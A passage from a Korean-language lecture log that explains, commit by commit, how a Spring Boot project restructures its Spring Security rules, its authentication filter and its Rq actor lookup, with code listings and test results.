  - `requestMatchers(HttpMethod.GET, 경로...)`처럼 첫 인자로 HTTP 메서드를 주면, 경로가 맞고 **메서드도 `GET`인 요청**에만 이 규칙이 적용됩니다. 같은 `/api/v1/posts/1`이라도 `PUT`(수정)이나 `DELETE`(삭제)는 여기에 걸리지 않고 아래 [39]로 내려가 로그인이 필요해집니다. 경로는 여러 개를 이어 적을 수 있습니다.
  - `{id:\\d+}`는 **경로 변수에 정규식 조건**을 붙인 것입니다. `{이름:정규식}` 형식이고, 자바 문자열 안이라 역슬래시를 두 번 적은 `\\d+`는 정규식 `\d+`, 즉 "숫자 한 개 이상"입니다. 그래서 `/api/v1/posts/1`은 맞고 `/api/v1/posts/abc`는 맞지 않습니다.
  - 순서대로 글 목록, 글 단건, 댓글 목록, 댓글 단건 조회입니다.
- **[30~33]** 로그인과 로그아웃은 메서드를 지정하지 않았으므로 어떤 HTTP 메서드든 허용합니다. 로그인은 인증정보를 받기 위해 하는 것이니 당연히 로그인 없이 부를 수 있어야 합니다.
- **[34~37]** 회원가입(`POST /api/v1/members`)도 로그인 없이 부를 수 있어야 합니다. 같은 주소라도 메서드가 `POST`일 때만 허용합니다.
- **[38]** 119강의 관리자 규칙은 그대로 둡니다. 아래 [39]보다 위에 있어야 관리자용 API가 이 규칙에 걸립니다.
- **[39]** 위의 규칙에 걸리지 않은 **나머지 `/api/` 요청은 모두 인증이 필요**합니다. `authenticated()`는 `SecurityContextHolder`에 인증된 `Authentication`이 있어야 통과한다는 뜻이고, 그것은 114강부터 `CustomAuthenticationFilter`가 apiKey나 엑세스 토큰으로 인증에 성공했을 때 넣어 줍니다. 인증정보가 없으면 119강의 `authenticationEntryPoint`가 401 `401-1`로 응답합니다.
  - 글 쓰기·수정·삭제, 댓글 쓰기·수정·삭제, `GET /api/v1/members/me`가 여기에 해당합니다.
- **[40]** `/api/`가 아닌 요청(홈 화면, `/h2-console/**`, `/favicon.ico` 등)은 모두 허용합니다.
  - 그래서 115까지 있던 `/favicon.ico`, `/h2-console/**` 허용 규칙은 이 줄에 포함되므로 지웠습니다.
  - 115까지는 `/**`로 모두 허용하고 `anyRequest().authenticated()`가 뒤에 붙어 있어 실제로는 쓰이지 않았습니다(97강). 이번에는 반대로 "`/api/`는 기본적으로 잠그고, 필요한 것만 연다"는 방식이 되었습니다. 새 API를 추가했는데 규칙을 깜빡해도 로그인 없이 열려 버리지 않으므로 더 안전합니다.

| 경우 | 요청 | 결과 |
|---|---|---|
| 글 목록·단건 조회 | `GET /api/v1/posts`, `GET /api/v1/posts/1`, 인증정보 없음 | [23~29]에서 허용 |
| 로그인 | `POST /api/v1/members/login`, 인증정보 없음 | [30~33]에서 허용 |
| 회원가입 | `POST /api/v1/members`, 인증정보 없음 | [34~37]에서 허용 |
| 글 쓰기, 로그인 안 함 | `POST /api/v1/posts`, 인증정보 없음 | [39]에서 거절, 401, `401-1`, `로그인 후 이용해주세요.` |
| 글 쓰기, 로그인함 | `POST /api/v1/posts`, `Authorization: Bearer {apiKey}` | [39] 통과, `write` 실행 |
| 내 정보, 로그인 안 함 | `GET /api/v1/members/me`, 인증정보 없음 | [39]에서 거절, 401, `401-1` |
| API가 아닌 요청 | `GET /h2-console` | [40]에서 허용 |

액션 메서드 안의 `rq.getActor()`는 아직 그대로 있고, 거기서도 다시 인증을 합니다. 이 중복은 122강에서 정리합니다.

**테스트 결과**: `./gradlew test` 37개 중 1개 실패

- 실패: `ApiV1PostControllerTest > 글 쓰기, without authorization header`

### 커밋 117: 글 쓰기 비로그인 테스트에서 `handler()` 검사 제거 (120강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t10`(글 쓰기, without authorization header)에서 처리한 컨트롤러·메서드를 검사하는 `handler()` 두 줄 삭제 |

강의 노트의 커밋 제목대로 "이제 로그인 하지 않은 사람의 요청은 액션메서드에 진입조차 할 수 없이 사전에 입구컷 당함"을 테스트에 반영합니다. 113과 같은 이유로, 요청이 컨트롤러까지 가지 않으므로 처리한 핸들러를 검사하는 줄을 지웁니다. 116에서 깨졌던 `t10`을 통과시키는 커밋입니다.

#### 코드 상세 설명

> 줄 번호는 117 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`**

```java
222      @Test
223      @DisplayName("글 쓰기, without authorization header")
224      void t10() throws Exception {
225          ResultActions resultActions = mvc
226                  .perform(
227                          post("/api/v1/posts")
228                                  .contentType(MediaType.APPLICATION_JSON)
229                                  .content("""
230                                          {
231                                              "title": "제목",
232                                              "content": "내용"
233                                          }
234                                          """)
235                  )
236                  .andDo(print());
237
238          resultActions
239                  .andExpect(status().isUnauthorized())
240                  .andExpect(jsonPath("$.resultCode").value("401-1"))
241                  .andExpect(jsonPath("$.msg").value("로그인 후 이용해주세요."));
242      }
```

- **[225~236]** `Authorization` 헤더도 쿠키도 없이 글 쓰기를 요청합니다. 필터는 인증정보가 없으므로 그냥 통과시키고(110강), 116의 `/api/*/**` `authenticated()` 규칙에서 거절됩니다.
- **[238]** 이 줄 바로 아래에 있던 `handler().handlerType(ApiV1PostController.class)`, `handler().methodName("write")` 두 줄을 지웠습니다.
- **[239~241]** 응답 검사는 그대로입니다. 115까지는 `write` 안의 `rq.getActor()`가 이 응답을 만들었고, 이제는 119강의 `authenticationEntryPoint`가 같은 응답을 만듭니다. 응답을 만드는 곳만 바뀌고 클라이언트가 받는 결과는 같습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 121강: 글 상세보기를 로그인한 사람만 가능하게 바꿨다가 원상복구

120강에서 만든 규칙이 얼마나 쉽게 바뀌는지 확인하는 실험입니다. 글 상세보기(`GET /api/v1/posts/{id}`)를 로그인한 사람만 볼 수 있게 하려면, 액션 메서드를 건드릴 필요 없이 `SecurityConfig`의 `permitAll` 목록에서 그 경로 한 줄만 빼면 됩니다. 그러면 그 요청은 아래쪽 `/api/*/**` `authenticated()` 규칙에 걸립니다. 컨트롤러 코드 대신 설정으로 접근 권한을 정하는 **선언적 처리**의 장점이 이것입니다.

강의 제목대로 실험이 끝나면 원래대로 되돌립니다. 커밋은 두 개로, 118에서 그 줄을 빼고 119에서 다시 넣습니다. 119가 끝나면 코드는 117과 같습니다.

### 커밋 118: 글 단건조회를 로그인한 사람만 가능하게 (121강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `GET` `permitAll` 목록에서 `"/api/*/posts/{id:\\d+}"` 한 줄 삭제 |

강의 노트의 커밋 제목대로 "글 상세보기 API는 인증된 사람만 가능하도록 선언적으로 처리"합니다. `ApiV1PostController`는 바뀌지 않습니다.

이 커밋에서는 `ApiV1PostControllerTest`의 `글 단건조회`(`t4`)와 `글 단건조회, 404`(`t6`)가 깨집니다. 두 테스트는 인증정보 없이 `GET /api/v1/posts/{id}`를 요청하고 각각 200과 404 응답을 기대하는데, 이제 이 요청은 로그인이 필요해져 401로 거절되기 때문입니다. 실험용 커밋이므로 테스트는 고치지 않고, 119에서 설정을 되돌립니다.

#### 코드 상세 설명

> 줄 번호는 118 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
23                                  .requestMatchers(
24                                          HttpMethod.GET,
25                                          "/api/*/posts",
26                                          "/api/*/posts/{postId:\\d+}/comments",
27                                          "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
28                                  ).permitAll()
...
37                                  .requestMatchers("/api/*/adm/**").hasRole("ADMIN")
38                                  .requestMatchers("/api/*/**").authenticated()
39                                  .anyRequest().permitAll()
```

- **[25~26]** 이 두 줄 사이에 있던 `"/api/*/posts/{id:\\d+}"`를 지웠습니다. 이제 `GET /api/v1/posts/1`은 [23~28]의 어느 경로에도 맞지 않습니다.
- **[38]** 그래서 위에서부터 차례로 맞춰 보다가 이 `/api/*/**` 규칙에 처음으로 걸리고, 인증이 필요해집니다. 로그인하지 않았으면 119강의 `authenticationEntryPoint`가 401 `401-1`로 응답합니다.
- 글 목록([25])과 댓글 조회([26~27])는 그대로 누구나 볼 수 있습니다. 한 줄만 빼서 그 API 하나의 접근 권한만 바꾼 것입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그인 안 함 | `GET /api/v1/posts/1`, 인증정보 없음 | 401, `401-1`, `로그인 후 이용해주세요.` (117까지는 200, 글 정보) |
| 로그인함 | `GET /api/v1/posts/1`, `Authorization: Bearer {apiKey}` | 200, 글 정보 |
| 글 목록, 로그인 안 함 | `GET /api/v1/posts`, 인증정보 없음 | 200, 글 목록 (변화 없음) |

**테스트 결과**: `./gradlew test` 37개 중 2개 실패

- 실패: `ApiV1PostControllerTest > 글 단건조회`
- 실패: `ApiV1PostControllerTest > 글 단건조회, 404`

### 커밋 119: 글 단건조회를 다시 누구나 가능하게 원상복구 (121강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | 118에서 지운 `"/api/*/posts/{id:\\d+}"`를 `GET` `permitAll` 목록에 다시 추가 |

121강의 실험을 끝내고 원상복구합니다. `SecurityConfig.java`는 117과 똑같아지고, 글 상세보기는 다시 로그인 없이 볼 수 있습니다. 118에서 깨졌던 `t4`, `t6`이 기대하는 동작으로 돌아갑니다.

#### 코드 상세 설명

> 줄 번호는 119 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
23                                  .requestMatchers(
24                                          HttpMethod.GET,
25                                          "/api/*/posts",
26                                          "/api/*/posts/{id:\\d+}",
27                                          "/api/*/posts/{postId:\\d+}/comments",
28                                          "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
29                                  ).permitAll()
```

- **[26]** 다시 넣은 줄입니다. `GET /api/v1/posts/1` 같은 글 단건조회가 이 규칙에 먼저 걸려 `permitAll`로 허용되므로, 아래쪽 `/api/*/**` `authenticated()` 규칙까지 내려가지 않습니다. 116에서 설명한 규칙 그대로입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 122강: `Rq.getActor`의 자체 인증 제거, 필터에서 인증한 회원을 `Rq`에 저장

111강에서 필터에 인증 코드를 넣을 때, 그 로직이 `Rq.getActor`와 **중복**되며 나중에 `Rq.getActor` 쪽을 제거할 예정이라고 했습니다. 지금까지는 로그인이 필요한 요청 하나에 대해 `CustomAuthenticationFilter`가 한 번, 액션 메서드 안의 `rq.getActor()`가 또 한 번, 헤더·쿠키에서 apiKey와 엑세스 토큰을 꺼내 회원을 알아냈습니다.

120강부터는 `rq.getActor()`를 부르는 액션 메서드(글·댓글 쓰기·수정·삭제, 내 정보)가 모두 `authenticated()` 규칙 아래에 있으므로, 액션 메서드가 실행되었다면 필터가 이미 인증을 마친 것입니다. 그래서 `Rq.getActor`는 더 이상 스스로 인증할 필요가 없습니다. 필터가 인증에 성공한 회원을 `Rq`의 `actor` 필드에 넣어 두고, 액션 메서드는 그것을 꺼내 쓰기만 하면 됩니다.

강의 노트는 이때 `Rq`에 `@RequestScope`를 다는 것이 **필수**라고 짚습니다. `Rq`에 `actor` 변수가 생겼고, 이 변수는 **요청마다 따로** 존재해야 하기 때문입니다. 스프링 빈은 기본적으로 애플리케이션 전체에 객체가 하나뿐이어서, 그대로 두면 여러 요청이 같은 `actor` 필드를 함께 쓰게 됩니다.

### 커밋 120: `Rq.getActor`의 인증 로직 제거, 필터에서 `rq.setActor`로 저장 (122강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | 헤더·쿠키에서 인증정보를 꺼내 회원을 알아내던 `getActor()` 메서드 전체와 `MemberService` 필드 삭제. 대신 `@Getter`, `@Setter`를 붙인 `actor` 필드 추가. 클래스에 `@RequestScope` 추가 |
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 인증에 성공한 회원을 `rq.setActor(member)`로 `Rq`에 저장하는 한 줄 추가 |

인증은 이제 요청당 필터에서 딱 한 번만 합니다. 컨트롤러의 `rq.getActor()` 호출은 그대로 두어도 되므로 컨트롤러 코드는 바뀌지 않습니다.

#### 코드 상세 설명

> 줄 번호는 120 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
 1  package com.back.global.rq;
 2
 3  import com.back.domain.member.member.entity.Member;
 4  import jakarta.servlet.http.Cookie;
 5  import jakarta.servlet.http.HttpServletRequest;
 6  import jakarta.servlet.http.HttpServletResponse;
 7  import lombok.Getter;
 8  import lombok.RequiredArgsConstructor;
 9  import lombok.Setter;
10  import org.springframework.stereotype.Component;
11  import org.springframework.web.context.annotation.RequestScope;
12
13  import java.util.Arrays;
14  import java.util.Optional;
15
16  @RequestScope
17  @Component
18  @RequiredArgsConstructor
19  public class Rq {
20      private final HttpServletRequest req;
21      private final HttpServletResponse resp;
22
23      @Getter
24      @Setter
25      private Member actor;
26
27      public String getHeader(String name, String defaultValue) {
```

- **[25]** `getActor()` 메서드가 있던 자리에 `Member actor` 필드가 들어갔습니다. 지워진 `getActor()`는 약 55줄짜리 메서드로, 하던 일은 다음과 같습니다.
  1. `Authorization` 헤더가 있으면 `Bearer` 형식인지 보고(아니면 `401-2`) apiKey와 엑세스 토큰을 나누고, 없으면 쿠키에서 꺼냄
  2. apiKey가 비어 있으면 `401-1`(`로그인 후 이용해주세요.`)
  3. 엑세스 토큰이 유효하면 토큰 안의 `id`, `username`, `name`으로 `Member`를 만들고, 아니면 apiKey로 DB에서 회원을 찾음(없으면 `401-3`)
  4. 엑세스 토큰이 왔는데 유효하지 않았다면 새로 발급해 쿠키와 헤더에 실어 줌

  이 과정은 111강부터 `CustomAuthenticationFilter.work`가 똑같이 하고 있었습니다. 그래서 `Rq`에서는 지우고, 필터가 알아낸 결과(`Member`)만 받아 둡니다.
- **[23~24]** 롬복의 `@Getter`, `@Setter`를 필드에 붙이면 `getActor()`, `setActor(Member)` 메서드가 자동으로 만들어집니다.
  - 자동으로 만들어진 `getActor()`는 이름과 반환 타입이 지운 메서드와 같습니다. 그래서 `ApiV1PostController`, `ApiV1PostCommentController`, `ApiV1MemberController`의 `rq.getActor()` 호출을 하나도 고치지 않아도 됩니다. 다만 이제는 인증을 하지 않고 필드 값을 돌려주기만 합니다.
  - `setActor`는 ② 필터에서 씁니다.
- **[16]** `@RequestScope`는 이 빈을 **HTTP 요청마다 새로 만들고, 요청이 끝나면 버리라**는 뜻입니다.
  - 스프링 빈은 따로 정하지 않으면 애플리케이션 전체에 객체가 하나뿐(싱글톤)이고, 모든 요청이 그 하나를 함께 씁니다. 지금까지 `Rq`는 `req`, `resp`만 들고 있어 문제가 없었지만, 이제는 "이번 요청을 보낸 회원"인 `actor`를 필드에 저장합니다. 싱글톤이면 A의 요청이 넣어 둔 `actor`를 동시에 처리 중인 B의 요청이 덮어쓰거나 읽을 수 있습니다.
  - `@RequestScope`를 붙이면 요청마다 `Rq`가 따로 있으므로 `actor`도 요청마다 따로 있습니다. 강의 노트가 "필수"라고 한 이유입니다. 114강의 `SecurityContext`가 요청마다 따로 관리되는 것과 같은 성격입니다.
- **[20~21]** `private final MemberService memberService;` 필드를 지웠습니다. DB 조회와 토큰 해석은 필터만 하므로 `Rq`는 더 이상 `MemberService`가 필요 없습니다. 같은 이유로 `MemberService`, `ServiceException`, `Map` import도 지웠습니다.

**② `CustomAuthenticationFilter.java`**

```java
112          if (member == null) {
113              member = memberService
114                      .findByApiKey(apiKey)
115                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
116          }
117
118          if (isAccessTokenExists && !isAccessTokenValid) {
119              String actorAccessToken = memberService.genAccessToken(member);
120
121              rq.setCookie("accessToken", actorAccessToken);
122              rq.setHeader("Authorization", actorAccessToken);
123          }
124
125          rq.setActor(member);
126
127          Collection<? extends GrantedAuthority> authorities = member.isAdmin() ?
128                  List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of();
...
144          SecurityContextHolder
145                  .getContext()
146                  .setAuthentication(authentication);
147
148          filterChain.doFilter(request, response);
```

- **[125]** 새로 넣은 줄입니다. [112~123]까지 와서 인증에 성공한 `member`를 `Rq`에 저장합니다. 이후 같은 요청 안에서 액션 메서드가 `rq.getActor()`를 부르면 이 `member`를 받습니다.
  - 엑세스 토큰이 유효했다면 `member`는 토큰 안의 `id`, `username`, `name`만 담은 객체이고, 아니면 DB에서 찾은 회원입니다. 지운 `Rq.getActor()`가 돌려주던 것과 같습니다.
- **[127~146]** 같은 `member`로 시큐리티용 `SecurityUser`와 `Authentication`을 만들어 `SecurityContextHolder`에 넣는 부분은 그대로입니다(114~118강). 즉 인증 결과를 **시큐리티용(`SecurityContextHolder`)** 과 **우리 코드용(`Rq.actor`)** 두 곳에 함께 남깁니다.
- 인증정보가 없는 요청은 [125]까지 오지 않으므로 `actor`는 `null`인 채로 남습니다. 하지만 `rq.getActor()`를 부르는 액션 메서드는 모두 116의 `/api/*/**` `authenticated()` 규칙 아래에 있어서, 인증되지 않은 요청은 그 전에 시큐리티가 `401-1`로 막습니다. 그래서 지운 `getActor()`의 `401-1` 체크도 필요 없어졌습니다.

| 경우 | 요청 | 119까지 | 120부터 |
|---|---|---|---|
| 글 쓰기, 로그인함 | `POST /api/v1/posts`, `Authorization: Bearer {apiKey}` | 필터에서 인증, `write` 안의 `rq.getActor()`에서 한 번 더 인증 | 필터에서만 인증, `rq.getActor()`는 저장된 회원을 돌려줌 |
| 글 쓰기, 로그인 안 함 | `POST /api/v1/posts`, 인증정보 없음 | 시큐리티가 401, `401-1` | 같음 |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 123강: 인증된 회원을 시큐리티 `Principal`에서 복원

122강에서는 필터가 인증한 회원을 `Rq`의 `actor` 필드에 넣어 두었습니다. 그런데 필터는 같은 정보를 이미 한 군데 더 남기고 있습니다. 114강부터 `SecurityContextHolder`에 `Authentication`을 넣고 있고, 그 안의 `principal`이 115강에서 만든 `SecurityUser`(id, username, name, 권한)입니다. 같은 정보를 두 곳에 들고 있을 필요는 없습니다.

그래서 이번 강에서는 `Rq.actor` 필드를 없애고, `rq.getActor()`가 부를 때마다 `SecurityContextHolder`에서 `SecurityUser`를 꺼내 `Member`로 **복원**하도록 바꿉니다. 인증 결과는 이제 시큐리티(`SecurityContextHolder`) 한 곳에만 있습니다.

강의 노트는 이에 따라 `Rq`의 `@RequestScope`도 제거한다고 짚습니다. `actor`처럼 요청마다 달라야 하는 필드가 다시 없어졌기 때문입니다. 요청마다 따로 있어야 하는 "현재 사용자" 정보는 `SecurityContext`가 맡습니다(124강에서 설명).

### 커밋 121: `Rq.getActor`가 `SecurityContextHolder`의 `SecurityUser`로 회원 복원 (123강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `@RequestScope`와 `@Getter`/`@Setter`가 붙은 `actor` 필드 삭제. 대신 `SecurityContextHolder`의 `principal`에서 `Member`를 만들어 돌려주는 `getActor()` 메서드 추가 |
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 122강에서 넣은 `rq.setActor(member);` 한 줄 삭제 |

컨트롤러의 `rq.getActor()` 호출은 이번에도 그대로입니다. 메서드 이름과 반환 타입(`Member`)이 같기 때문입니다.

#### 코드 상세 설명

> 줄 번호는 121 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
16  @Component
17  @RequiredArgsConstructor
18  public class Rq {
19      private final HttpServletRequest req;
20      private final HttpServletResponse resp;
21
22      public Member getActor() {
23          return Optional.ofNullable(
24                          SecurityContextHolder
25                                  .getContext()
26                                  .getAuthentication()
27                  )
28                  .map(Authentication::getPrincipal)
29                  .filter(principal -> principal instanceof SecurityUser)
30                  .map(principal -> (SecurityUser) principal)
31                  .map(securityUser -> new Member(securityUser.getId(), securityUser.getUsername(), securityUser.getName()))
32                  .orElse(null);
33      }
```

- **[16]** 122강에서 붙였던 `@RequestScope`가 없어졌습니다. `Rq`에 요청마다 달라지는 필드(`actor`)가 다시 없으므로, 기본값인 싱글톤(애플리케이션에 객체 하나)으로 돌아갑니다. `req`, `resp`는 122강 이전처럼 스프링이 요청마다 알맞은 객체로 연결해 줍니다.
- **[22~33]** `Optional` 체인으로 한 단계씩 꺼냅니다. 중간에 하나라도 비면 끝까지 건너뛰고 [32]의 `null`이 나옵니다.
  - **[23~27]** `SecurityContextHolder.getContext().getAuthentication()`은 114강에서 필터가 넣어 둔 `Authentication`입니다. 인증되지 않은 요청이면 없을 수 있으므로 `Optional.ofNullable`로 감쌉니다.
  - **[28]** `Authentication::getPrincipal`은 "누가"에 해당하는 객체입니다. 필터가 `new UsernamePasswordAuthenticationToken(user, ...)`의 첫 번째 인자로 넣은 `SecurityUser`가 여기서 나옵니다.
  - **[29~30]** 로그인하지 않은 요청에서는 시큐리티가 `principal` 자리에 `SecurityUser`가 아닌 다른 값을 넣어 둘 수 있습니다. 그래서 `instanceof`로 확인한 뒤에만 `SecurityUser`로 형변환합니다.
  - **[31]** `SecurityUser`의 `id`, `username`, `name`으로 `Member`를 만듭니다. 이 생성자(`Member(int id, String username, String name)`)는 84강에서 엑세스 토큰의 내용으로 `Member`를 만들 때 쓰던 것입니다(86강에서 `name` 추가). DB를 조회하지 않으므로 빠르지만, `password`·`apiKey` 같은 다른 필드는 비어 있습니다. 컨트롤러는 `getId()`, `getName()` 정도만 쓰고, 그 이상이 필요한 곳(`me()`)은 이미 `memberService.findById(rq.getActor().getId())`로 DB에서 다시 찾고 있습니다.
- `SecurityUser`가 **id와 name을 들고 있는 이유**가 여기서 드러납니다. 115강에서 `User`를 상속해 `id`, `name`을 추가했기 때문에, 시큐리티 쪽 정보만으로 `Member`를 다시 만들 수 있습니다.

**② `CustomAuthenticationFilter.java`**

```java
118          if (isAccessTokenExists && !isAccessTokenValid) {
119              String actorAccessToken = memberService.genAccessToken(member);
120
121              rq.setCookie("accessToken", actorAccessToken);
122              rq.setHeader("Authorization", actorAccessToken);
123          }
124
125          Collection<? extends GrantedAuthority> authorities = member.isAdmin() ?
126                  List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of();
...
142          SecurityContextHolder
143                  .getContext()
144                  .setAuthentication(authentication);
```

- **[124]** 이 자리에 있던 `rq.setActor(member);`를 지웠습니다. `Rq`에 `setActor`가 없어졌으니 남아 있으면 컴파일되지 않습니다.
- 이제 필터가 인증 결과를 남기는 곳은 **[142~144]의 `SecurityContextHolder` 한 곳**입니다. `rq.getActor()`는 여기서 꺼내 씁니다.

| | 122강(커밋 120) | 123강(커밋 121) |
|---|---|---|
| 인증 결과 저장 | `SecurityContextHolder`와 `Rq.actor` 두 곳 | `SecurityContextHolder` 한 곳 |
| `rq.getActor()` | 필드 값 반환 | `SecurityUser`로 `Member`를 새로 만들어 반환 |
| `Rq` 스코프 | `@RequestScope` (필수) | 싱글톤 |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 124강: 시큐리티 컨텍스트는 요청마다 따로 있다 (커밋 없음)

123강에서 `Rq`의 `@RequestScope`를 지워도 되는 이유를 설명하는 개념 강의입니다. 강의 노트 내용을 정리합니다.

**`SecurityContext`란?** "지금 이 요청을 보낸 사람이 누구인지"를 담는 공간입니다. 학교 정문에서 신분증을 보여 주면 경비원이 "이 학생은 2학년 3반 김철수"라고 적어 두는 노트에 비유할 수 있습니다. 이 노트는 요청을 처리하는 동안(컨트롤러가 응답을 보내기 전까지) 유지됩니다.

**생명주기**

| 단계 | 무슨 일이 일어나나 | 우리 코드에서는 |
|---|---|---|
| 1. 요청이 들어옴 | 아직 누가 보냈는지 모름 | - |
| 2. 인증 | 신분증(토큰, apiKey 등)을 확인하고 `SecurityContext`에 기록 | `CustomAuthenticationFilter`가 `setAuthentication` |
| 3. 인가 | 기록된 정보로 이 기능을 써도 되는지 판단 | `SecurityConfig`의 `hasRole`, `authenticated()` |
| 4. 요청 처리 끝 | `SecurityContext`가 비워지고, 다음 요청은 처음부터 다시 | - |

**왜 이렇게 할까?** 여러 사람이 동시에 요청을 보내도 각 요청의 `SecurityContext`가 따로 관리되므로 정보가 섞이지 않습니다. 그리고 매 요청마다 이 사람이 누구인지 새로 확인합니다.

> 한마디로, `SecurityContext`는 "요청이 들어올 때부터 나갈 때까지, 이 요청의 주인이 누구인지 기억해 주는 임시 메모장"입니다.

그래서 `Rq`가 싱글톤이어도 `rq.getActor()`는 항상 **지금 처리 중인 요청**의 사용자를 돌려줍니다. 요청마다 달라지는 값은 `Rq`의 필드가 아니라 `SecurityContextHolder`에 있기 때문입니다. 122강에서 `@RequestScope`가 필수였던 것과 정확히 반대 상황입니다.

## 125강: 수동으로 만들던 JSON을 잭슨(`ObjectMapper`)으로

지금까지 필터와 시큐리티 설정에서 오류 응답 JSON을 텍스트 블록(`"""..."""`)에 `formatted`로 값을 끼워 넣어 손으로 만들었습니다(112강, 119강). 이 방식은 `msg`에 큰따옴표(`"`)나 줄바꿈이 들어가면 JSON 문법이 깨지고, 필드가 늘어나면 문자열도 직접 고쳐야 합니다.

컨트롤러가 `RsData`를 반환하면 스프링이 알아서 JSON으로 바꿔 주는데, 그 일을 하는 것이 **잭슨(Jackson)의 `ObjectMapper`** 입니다. 필터나 시큐리티 핸들러처럼 컨트롤러 밖에서 직접 응답을 쓰는 곳에서도 이 `ObjectMapper`를 주입받아 쓰면, 컨트롤러 응답과 똑같은 규칙으로 JSON이 만들어집니다.

커밋은 셋으로 나뉩니다. 먼저 바꿀 동작을 지키는 테스트를 추가하고(122), 필터(123)와 시큐리티 설정(124)을 차례로 바꿉니다.

### 커밋 122: Authorization 헤더가 Bearer 형식이 아닐 때 테스트 추가 (125강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `Authorization: key`처럼 `Bearer`로 시작하지 않는 헤더로 요청하면 401 `401-2`가 오는지 확인하는 `t8` 추가 |

다음 커밋에서 필터의 오류 응답을 만드는 방법을 바꿀 예정이므로, 그 응답을 확인하는 테스트를 먼저 만들어 둡니다. 지금 코드에서도 통과하는 테스트입니다. 바꾼 뒤에도 통과하면 응답이 똑같이 유지된 것입니다.

#### 코드 상세 설명

> 줄 번호는 122 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
229      @Test
230      @DisplayName("Authorization 헤더가 Bearer 형식이 아닐 때 오류")
231      void t8() throws Exception {
232          ResultActions resultActions = mvc
233                  .perform(
234                          get("/api/v1/members/me")
235                                  .header("Authorization", "key")
236                  )
237                  .andDo(print());
238
239          resultActions
240                  .andExpect(status().isUnauthorized())
241                  .andExpect(jsonPath("$.resultCode").value("401-2"))
242                  .andExpect(jsonPath("$.msg").value("Authorization 헤더가 Bearer 형식이 아닙니다."));
243      }
```

- **[235]** 헤더 값이 `key`뿐입니다. 필터의 `work`는 헤더가 비어 있지 않으면 `Bearer `로 시작하는지 확인하고, 아니면 `ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.")`를 던집니다(108강). 이 예외는 112강부터 필터의 `doFilterInternal`이 잡아서 직접 JSON으로 응답합니다.
- **[240~242]** 상태 코드 401, `resultCode`, `msg`를 확인합니다. 응답이 필터에서 끝나므로 `handler()` 검사는 없습니다(컨트롤러까지 가지 않음).

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

### 커밋 123: 필터의 오류 응답 JSON을 `ObjectMapper`로 생성 (125강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `ObjectMapper` 필드 추가(생성자 주입). `ServiceException`을 잡았을 때 텍스트 블록 대신 `objectMapper.writeValueAsString(rsData)`로 JSON 작성 |

#### 코드 상세 설명

> 줄 번호는 123 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomAuthenticationFilter.java`**

```java
21  import tools.jackson.databind.ObjectMapper;
...
28  @Component
29  @RequiredArgsConstructor
30  public class CustomAuthenticationFilter extends OncePerRequestFilter {
31      private final MemberService memberService;
32      private final Rq rq;
33      private final ObjectMapper objectMapper;
34
35      @Override
36      protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
37          logger.debug("Processing request for " + request.getRequestURI());
38
39          try {
40              work(request, response, filterChain);
41          } catch (ServiceException e) {
42              RsData<Void> rsData = e.getRsData();
43              response.setContentType("application/json;charset=UTF-8");
44              response.setStatus(rsData.statusCode());
45              response.getWriter().write(
46                      objectMapper.writeValueAsString(rsData)
47              );
48          }
49      }
```

- **[21]** 패키지가 `com.fasterxml.jackson`이 아니라 `tools.jackson`입니다. 스프링부트 4는 잭슨 3을 쓰는데, 잭슨 3부터 패키지 이름이 `tools.jackson`으로 바뀌었습니다. (`@JsonIgnore` 같은 어노테이션은 예전 패키지 `com.fasterxml.jackson.annotation` 그대로입니다. `RsData`가 그렇게 import하고 있습니다.)
- **[33]** `final` 필드이므로 `@RequiredArgsConstructor`가 만든 생성자로 주입됩니다. 스프링부트가 미리 빈으로 등록해 둔 `ObjectMapper`, 즉 컨트롤러 응답을 JSON으로 바꿀 때 쓰는 것과 같은 객체입니다.
